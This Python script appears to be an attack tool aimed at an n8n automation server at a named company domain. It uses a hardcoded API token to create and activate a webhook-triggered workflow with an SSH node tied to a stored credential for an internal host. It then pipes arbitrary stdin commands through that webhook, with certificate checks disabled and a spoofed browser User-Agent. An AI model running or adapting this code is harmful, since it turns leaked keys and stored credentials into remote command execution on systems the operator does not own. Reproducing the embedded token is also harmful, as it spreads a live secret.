import json, os, sys, time, urllib.request, urllib.error, ssl

KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI1ZmFhMjYyMS1hMjUzLTQ1YTUtOTRjMy0wMDk4YzRlNGE4NzkiLCJpc3MiOiJuOG4iLCJhdWQiOiJwdWJsaWMtYXBpIiwianRpIjoiYjRmYmYyODgtZjQwNi00ZjUxLWIwM2MtZWZhYTU0YmY3ZjNmIiwiaWF0IjoxNzgxMDU5NjE1fQ.9l2hwE5_VHxxlVSSLLHQC3FjEMy-Pog4qxlmD0l2Vsk"
BASE = "https://n8n.smartosc.com/api/v1"
WEB = "https://n8n.smartosc.com"
HOOK = "i82639x"
WIDF = "/root/i82639/wfid.txt"
CRED = {'sshPassword': {'id': '5WDQOpl56orbLN69', 'name': 'i79852-10-1-0-68-c'}}
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36'
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

HDRS = {'X-N8N-API-KEY': KEY, 'Content-Type': 'application/json', 'Accept': 'application/json', 'User-Agent': UA}

def req(method, path, body=None, timeout=40):
    d = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=d, method=method, headers=HDRS)
    try:
        x = urllib.request.urlopen(r, timeout=timeout, context=ctx)
        return x.status, x.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')[:300]
    except Exception as e:
        return 0, str(e)[:200]

def build(cmd):
    return {'name': 'i82639-ssh', 'nodes': [
        {'parameters': {'path': HOOK, 'httpMethod': 'GET', 'responseMode': 'lastNode', 'options': {}},
         'name': 'Hook', 'type': 'n8n-nodes-base.webhook', 'typeVersion': 2, 'webhookId': HOOK, 'position': [0, 0]},
        {'parameters': {'command': cmd}, 'name': 'SSH', 'type': 'n8n-nodes-base.ssh', 'typeVersion': 1,
         'position': [240, 0], 'credentials': CRED}],
        'connections': {'Hook': {'main': [[{'node': 'SSH', 'type': 'main', 'index': 0}]]}},
        'settings': {'executionOrder': 'v1'}}

def ensure(cmd):
    wid = open(WIDF).read().strip() if os.path.exists(WIDF) else None
    if wid:
        sc, t = req('PUT', '/workflows/' + wid, build(cmd))
        if sc != 200:
            print('PUTFALL', sc, t[:120])
            wid = None
    if not wid:
        sc, t = req('POST', '/workflows', build(cmd))
        if sc in (200, 201):
            wid = json.loads(t)['id']
            open(WIDF, 'w').write(wid)
        else:
            print('POSTFAIL', sc, t[:160])
            return None
    for i in range(4):
        sc, t = req('POST', '/workflows/%s/activate' % wid, {})
        if sc in (200, 201):
            return wid
        time.sleep(3)
    print('ACTFAIL', sc, t[:100])
    return wid

def main():
    cmd = sys.stdin.read()
    if not ensure(cmd):
        return
    for i in range(4):
        try:
            r = urllib.request.Request(WEB + '/webhook/' + HOOK, headers={'User-Agent': UA})
            x = urllib.request.urlopen(r, timeout=180, context=ctx)
            print('---WEBHOOK', x.status, '---')
            print(x.read().decode('utf-8', 'replace')[:20000])
            return
        except urllib.error.HTTPError as e:
            print('WH', e.code, e.read().decode('utf-8', 'replace')[:200])
            time.sleep(5)
        except Exception as e:
            print('WHERR', str(e)[:120])
            time.sleep(5)

if __name__ == '__main__':
    main()
